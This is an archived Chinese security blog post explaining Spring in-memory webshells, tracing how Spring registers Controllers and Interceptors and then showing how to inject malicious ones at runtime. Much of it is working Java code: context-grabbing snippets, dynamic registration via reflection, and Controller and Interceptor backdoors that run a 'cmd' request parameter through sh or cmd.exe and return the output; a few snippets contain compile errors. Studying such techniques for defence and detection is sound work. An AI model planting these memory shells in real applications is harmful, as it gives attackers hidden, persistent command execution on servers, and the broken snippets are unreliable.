---
title: Spring内存马
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/08/06/Spring%E5%86%85%E5%AD%98%E9%A9%AC
published_at: '2025-08-06'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- memShell
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:ab174ff90118205ee6c252768aa5e41791e5760bc4c14a98692358cb56253363
---

> **原文标题**：Spring内存马
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/08/06/Spring%E5%86%85%E5%AD%98%E9%A9%AC>
> **发布日期**：2025-08-06 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[Java ↗](/categories/Java/)

ON THIS PAGE

发布2025.08.06

更新2025.08.06

阅读**约 7 分钟**

标签**1**

## 前言

Spring内存马常见的有两种，Controller内存马和Interceptor内存马，有了前面学习Tomcat的Filter、Servlet、Listener和Valve内存马的学习，学习Spring内存马感觉到是比较轻松的

## Spring基础

Spring的相关基础，都是之前在一点点瞎学习和审计SpringBoot系统中学到的，也不是很会整理和总结，就不误人子弟了。这里拿出一张我个人感觉不错的流程图，可以根据这个去跟一下Dispatcher的流程。

![Spring内存马](./images/01.webp)

## SpringController内存马

### 环境搭建

环境的配置与版本如下：

- SpringBoot2.6.13
- JDK8u65
- Maven3.9.8

在IDEA中新建项目，选择SpringBoot模块，类型设置为Maven，JDK我选择用JDK8u65。点击下一步

![Spring内存马](./images/02.webp)

这里我选的SpringBoot版本为2.6.13，依赖添加SpringWeb，点击创建即可

![Spring内存马](./images/03.webp)

新建一个Controller，文件内容如下，这样我们的基础环境就搭建好了

```jsx
@Controller
public class SpringController {

    @RequestMapping("/hello")
    @ResponseBody
    public String hello() {
        return "Hello World";
    }
}
```

![Spring内存马](./images/04.webp)

### 源码分析

#### Controller流程分析

个人感觉Spring的Controller和Tomcat的Servlet很相似，都作用于路由，可以通过某个特定的路径访问特定的业务逻辑

我们在Controller中下一个断点，走到这里，我们可以看到左下角堆栈信息

![Spring内存马](./images/05.webp)

进入`doDispatch`方法中，首先通过`getHandler`方法，获取到对应的Handler，然后再调用`getHandlerAdapter`方法获取到对应的适配器，最后去调用`ha.handler`

![Spring内存马](./images/06.webp)

在`getHandler`方法中，会寻找我们访问路径所对应的`HandlerMapping`，其中`HandlerMappings`中存在五个`HandlerMapping`，通过迭代器进行遍历，找到匹配的`HandlerMapping`

![Spring内存马](https://cdn.jsdelivr.net/gh/CurlySean/blogImage@main/img/1754363187678-fabcc53d-9273-4032-b276-8ad5894a57d4.png)

跟进`getHandler`方法，然后持续跟进`getHandlerInternal`，`mappingRegistry`中就存储着我们的路由信息，这里首先对`mappingRegistry`进行上锁，最后在finally块中，进行解锁，

![Spring内存马](./images/07.webp)

跟进`lookupHandlerMethod`方法，这里根据我们访问的路径，获取到了对应的路由

也就是说，我们只需要向mappingRegistry中添加恶意Controller的路由信息，就可以达到注入内存马的效果

![Spring内存马](./images/08.webp)

#### Controller注册流程

在`AbstractHandlerMethodMapping`的`initHanlderMethods`方法处下一个断点，来分析Controller注册流程

看到`initHandlerMethods`方法，遍历所有bean，传入`processCandidateBean`方法中来处理bean

![Spring内存马](./images/09.webp)

跟进`processCandidateBean`方法中，通过`getType`方法获取beanType，后续判断该Bean是否为`Handler`对象，如果是的话，就将其传入`detectHandlerMethods`方法中

![Spring内存马](./images/10.webp)

在`detectHandlerMethods`方法中，调用`getMappingForMethod`来获取到`Map`类methods，构成为`<Method,RequestMapping>`，后续通过遍历methods，调用`registerHandlerMethod`方法执行了注册Controller的操作

![Spring内存马](./images/11.webp)

持续跟进`registerHandlerMethod`，最后注册Controller的方法为`this.mappingRegistry.register`方法

![Spring内存马](./images/12.webp)

### 注册Controller

#### 获取上下文

对于内存马的注入，最重要的事情就是获取上下文，在Tomcat中获取说的上下文为`StandardContext`，对于Spring获取的就是`WebApplicationContext`。

获取上下文常用的方法有五种：

1. ContextLoader
2. WebApplicationContextUtils
3. RequestContextUtils
4. getAttribute
5. 反射获取

##### ContextLoader

直接通过ContextLoader获取，获取到当前`ContextLoader`创建的`WebApplicationContext`（一般ContextLoader会被ban）

```java
WebApplicationContext context = ContextLoader.getCurrentWebApplicationContext();
```

##### WebApplicationContextUtils

该工具类的`getWebApplicationContext`方法也是获取到`ContextLoaderListener`所创建的ROOT`WebApplicationContext`

```java
WebApplicationContext context = WebApplicationContextUtils.getWebApplicationContext(RequestContextUtils.getWebApplicationContext(((ServletRequestAttributes)RequestContextHolder.currentRequestAttributes()).getRequest()).getServletContext());
```

> 需要注意的是，在spring 5之后的的WebApplicationContextUtils已经没有getWebApplicationContext方法

##### RequestContextUtils

通过`RequestContextHolder`获取request，然后获取servletRequest后通过`RequestContextUtils`获取ROOT`WebApplicationContext`

```java
WebApplicationContext context = RequestContextUtils.getWebApplicationContext(((ServletRequestAttributes)RequestContextHolder.currentRequestAttributes()).getRequest());
```

##### getAttribute

用`RequestContextHolder`方法直接从键值`org.springframework.web.servlet.DispatcherServlet.CONTEXT`中获取Context即可

```java
WebApplicationContext context = (WebApplicationContext)RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);
```

##### 反射获取

最后也可以直接通过反射获取`WebApplicationContext`

```java
java.lang.reflect.Field filed = Class.forName("org.springframework.context.support.LiveBeansView").getDeclaredField("applicationContexts");
filed.setAccessible(true);
org.springframework.web.context.WebApplicationContext context =(org.springframework.web.context.WebApplicationContext) ((java.util.LinkedHashSet)filed.get(null)).iterator().next();
```

#### 注册Controller

在Spring2.5 - 3.1中使用`defaultAnnotationHandlerMapping`处理URL映射。在Spring3.1之后使用`RequestMappingHandlerMapping`方法

在模拟注册Controller时，一般有三种方法

##### registryMapping

根据上面的源码分析，可以直接将`Controller`直接注册进registryMapping

现在想要将`Controller`注册去，那么我们就要获取到registryMapping，而该参数可以直接通过调用`WebApplicationContext`的`getBean`方法获取，上面说了怎么获取上下文，因此使用以下代码即可获取registryMapping

```java
RequestMappingHandlerMapping mappingHandlerMapping = context.getBean(RequestMappingHandlerMapping.class);
```

在调用`RegistryMapping`注册时，需要传入三个参数：`RequestMappingInfo`、`Controller`、`Method`，因此这三个参数是我们所需要构造的

创建`RequestMappingInfo`，需要传入`PatternsRequestCondition`（Controller映射的URL）和`RequestMethodsRequestCondition`（HTTP的请求方法）

```java
PatternsRequestCondition url = new PatternsRequestCondition("/memShell");
RequestMethodsRequestCondition ms = new RequestMethodsRequestCondition();
RequestMappingInfo info = new RequestMappingInfo(url, ms, null, null, null, null, null);
```

恶意Controller就是我们的核心，内容如下

```java
@RestController
public class InjectedController {
    public InjectedController(){
    }
    public void cmd() throws Exception {
        HttpServletRequest request = ((ServletRequestAttributes) (RequestContextHolder.currentRequestAttributes())).getRequest();
        HttpServletResponse response = ((ServletRequestAttributes) (RequestContextHolder.currentRequestAttributes())).getResponse();
        if (request.getParameter("cmd") != null) {
            boolean isLinux = true;
            String osTyp = System.getProperty("os.name");
            if (osTyp != null && osTyp.toLowerCase().contains("win")) {
                isLinux = false;
            }
            String[] cmds = isLinux ? new String[]{"sh", "-c", request.getParameter("cmd")} : new String[]{"cmd.exe", "/c", request.getParameter("cmd")};
            InputStream in = Runtime.getRuntime().exec(cmds).getInputStream();
            Scanner s = new Scanner(in).useDelimiter("\\A");
            String output = s.hasNext() ? s.next() : "";
            response.getWriter().write(output);
            response.getWriter().flush();
            response.getWriter().close();
    }
}
```

最后需要创建`Method`，就是我们想要触发的Controller中的方法，这里我们通过反射获取该方法

```java
Method method = InjectedController.class.getMethod("cmd");
```

最后调用`RegistryMapping`方法进行注册即可

```java
requestMappingHandlerMapping.registerMapping(info, injectedController, method);
```

##### detectHandlerMethods

在上面分析注册流程时，`detectHandelerMethods`中，用`getMappingForMethod`获取了`RequestMappingInfo`，然后调用`registerHandlerMethod`方法进行调用

![Spring内存马](./images/13.webp)

这里由于`detectHandlerMethods`为protect作用域，因此需要通过反射调用该方法（在使用该方法注册Controller的时候，我们构造的恶意Controller需要用注解指定路径，例如`@RequestMapping("/backdoor")`）

```java
//在上下文中注册一个名为 dynamicController 的 Webshell controller
context.getBeanFactory().registerSingleton("dynamicController", Class.forName("org.example.springmvc.InjectedController").newInstance());
//从上下文中获得 RequestMappingHandlerMapping
org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping requestMappingHandlerMapping = context.getBean(org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping.class);
//反射获得 detectHandlerMethods Method
java.lang.reflect.Method m1 = org.springframework.web.servlet.handler.AbstractHandlerMethodMapping.class.getDeclaredMethod("detectHandlerMethods", Object.class);
m1.setAccessible(true);
//通过反射将 dynamicController 注册到 handlerMap 中
m1.invoke(requestMappingHandlerMapping, "dynamicController");
```

##### registerHandler

上面两种方法适用于spring3.1之后，`RequestMappingHandlerMapping`为映射器时。当使用`DefaultAnnotationHandlerMapping`作为映射器时，可以使用该类顶层父类的`registerHandler`方法来注册`controller`，但是不太常用了。

```java
//在上下文中注册一个名为 dynamicController 的 Webshell controller
context.getBeanFactory().registerSingleton("dynamicController", Class.forName("org.example.springmvc.InjectedController").newInstance());
//从上下文中获得 DefaultAnnotationHandlerMapping
org.springframework.web.servlet.mvc.annotation.DefaultAnnotationHandlerMapping  dh = context.getBean(org.springframework.web.servlet.mvc.annotation.DefaultAnnotationHandlerMapping.class);
//反射获得 registerHandler Method
java.lang.reflect.Method m1 = org.springframework.web.servlet.handler.AbstractUrlHandlerMapping.class.getDeclaredMethod("registerHandler", String.class, Object.class);
m1.setAccessible(true);
//将 dynamicController 和 URL 注册到 handlerMap 中
m1.invoke(dh, "/favicon", "dynamicController");
```

#### 完整测试代码

在真实环境下，肯定是不是这样注入的，而是通过jsp文件或者反序列化注入，但是Spring默认不支持JSP文件的解析，应该大部分都是通过反序列化注入的

```java
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.servlet.mvc.condition.PatternsRequestCondition;
import org.springframework.web.servlet.mvc.condition.RequestMethodsRequestCondition;
import org.springframework.web.servlet.mvc.method.RequestMappingInfo;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.IOException;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.util.Scanner;

@Controller
public class EvilController {

    @RequestMapping("/Evil")
    public void InjectController() throws ClassNotFoundException, InstantiationException, IllegalAccessException, NoSuchMethodException {
        //获取当前上下文环境
        WebApplicationContext context = (WebApplicationContext) RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);

        //手动注册Controller
        //从上下文中获得 RequestMappingHandlerMapping
        RequestMappingHandlerMapping r = context.getBean(RequestMappingHandlerMapping.class);
        //通过反射获得controller中的Method
        Method method = evalController.class.getDeclaredMethod("shell", HttpServletRequest.class, HttpServletResponse.class);
        //定义controller的路径
        PatternsRequestCondition url = new PatternsRequestCondition("/shell");
        //定义访问controller的HTTP方法（GET/POST）
        RequestMethodsRequestCondition ms = new RequestMethodsRequestCondition();
        // 5. 在内存中动态注册 controller
        RequestMappingInfo info = new RequestMappingInfo(url, ms, null, null, null, null, null);
        r.registerMapping(info, new evalController(), method);

    }

    public class evalController{
        public void shell(HttpServletRequest request, HttpServletResponse response) throws IOException {
            if (request.getParameter("cmd") != null) {
                boolean isLinux = true;
                String osTyp = System.getProperty("os.name");
                if (osTyp != null && osTyp.toLowerCase().contains("win")) {
                    isLinux = false;
                }
                String[] cmds = isLinux ? new String[]{"sh", "-c", request.getParameter("cmd")} : new String[]{"cmd.exe", "/c", request.getParameter("cmd")};
                InputStream in = Runtime.getRuntime().exec(cmds).getInputStream();
                Scanner s = new Scanner(in).useDelimiter("\\A");
                String output = s.hasNext() ? s.next() : "";
                response.getWriter().write(output);
                response.getWriter().flush();
            }
        }
    }
}
```

## SpringInterceptor内存马

Interceptor和Tomcat中的Filter过滤器很相似，但是还是有些差别。一般来说，Interceptor用来做日志记录，过滤器则用来拦截非法操作。

### 源码分析

#### Interceptor流程分析

在`doDispatch`方法中，调用`mppedHandler.applyPreHandle`方法

![Spring内存马](./images/14.webp)

跟进`applyPreHandle`，可以看到里面遍历调用了interceptor的`preHande`方法，如果其中有拦截器返回false，就会return

![Spring内存马](./images/15.webp)

这里从别的师傅那里，拿来一张图，该图展现了Filter、Controller、Interceptor中方法的执行顺序

![Spring内存马](./images/16.webp)

#### Interceptor注册流程

下断点在`DispathcerServlet.doDispatch`方法中，持续跟进`getHandler`方法，在该方法中调用了`getHandlerExecutionChain`方法

![Spring内存马](./images/17.webp)

跟进`getHandlerExecutionChain`，该方法遍历取出`adapedInterceptor`中的`Intercepter`，如果该interceptor符合条件，就添加到chain中（和Tomcat中的FilterChain也是比较像的）

![Spring内存马](./images/18.webp)

### 注册Interceptor

#### 获取上下文

获取上下文在上面的Controller内存马已经说过了，这里就不再赘述

#### 获取RequestMappingHandlerMapping

在`AbstractHandlerMappiing`类中，通过`addInterceptor`将拦截器添加至chain中。但该类为抽象类，如果遇到抽象类，那么我们应该去找他的实现类`RequestMappingHandler`

同样的`RequestMappingHandlerMapping`可以通过`getBean`方法从上下文中获取

```java
RequestMappingHandlerMapping mappingHandlerMapping = context.getBean(RequestMappingHandlerMapping.class);
```

#### 注册Interceptor

前面在Interceptor注册流程中分析到过，直接通过调用`adaptedInterceptors`的`add`方法添加即可

```java
TestInterceptor evilInterceptor=new TestInterceptor();
adtedinterceptors.add(evilInterceptor);
```

### 完整测试代码

完整测试代码如下

```java
import com.stoocea.Interceptor.TestInterceptor;
import org.junit.Test;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.ResponseBody;
import org.springframework.web.context.ContextLoader;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.servlet.handler.AbstractHandlerMapping;

import java.lang.reflect.Field;
import java.util.ArrayList;

@Controller
public class Evil2Controller {

    @GetMapping("/evil")
    @ResponseBody
    public String getEvilInterceptor() throws Exception{

        WebApplicationContext applicationContext=(org.springframework.web.context.WebApplicationContext) ((java.util.LinkedHashSet)field.get(null)).iterator().next();

        //通过ContextLoader.getCurrentWebApplicationContext() 来获取上下文
        WebApplicationContext applicationContext = ContextLoader.getCurrentWebApplicationContext();

        //通过IOC容器get到AbstractHandlerMapping
        AbstractHandlerMapping handlerMapping=applicationContext.getBean("requestMappingHandlerMapping", AbstractHandlerMapping.class);
        //反射获取adaptedInterceptors
        Field field1=AbstractHandlerMapping.class.getDeclaredField("adaptedInterceptors");
        field1.setAccessible(true);
        ArrayList<Object> adtedinterceptors =(ArrayList<Object>)field1.get(handlerMapping);
        //注册Interceptor
        TestInterceptor evilInterceptor=new TestInterceptor();
        adtedinterceptors.add(evilInterceptor);

        return "inject sucessfully";
    }

}
```

恶意的Interceptor如下

```java
import org.springframework.web.servlet.HandlerInterceptor;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.InputStream;
import java.io.PrintWriter;
import java.util.Scanner;

public class TestInterceptor  implements HandlerInterceptor {

    @Override
    public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler) throws Exception {
        String url = request.getRequestURI();
        PrintWriter writer = response.getWriter();

        if (request.getParameter("cmd") != null) {
            boolean isLinux = true;
            String osTyp = System.getProperty("os.name");
            if (osTyp != null && osTyp.toLowerCase().contains("win")) {
                isLinux = false;
            }
            String[] cmds = isLinux ? new String[]{"sh", "-c", request.getParameter("cmd")} : new String[]{"cmd.exe", "/c", request.getParameter("cmd")};
            InputStream in = Runtime.getRuntime().exec(cmds).getInputStream();
            Scanner s = new Scanner(in).useDelimiter("\\A");
            String output = s.hasNext() ? s.next() : "";
            response.getWriter().write(output);
            response.getWriter().flush();
        }
        return true;

    }
}
```

## 小结

不论是学习Tomcat内存马，还是Spring内存马的过程中，都能感觉到能够更好的理解其底层的原理，能够创造出天才的真是Tomcat和Spring！！！

[# memShell](/tags/memShell/)

[更新一篇
**PostgreSQL-JDBC-Attack**](/2025/08/07/PostgreSQL-JDBC-Attack/)
[更早一篇
**Agent内存马**](/2025/08/05/JavaAgent%E5%86%85%E5%AD%98%E9%A9%AC/)
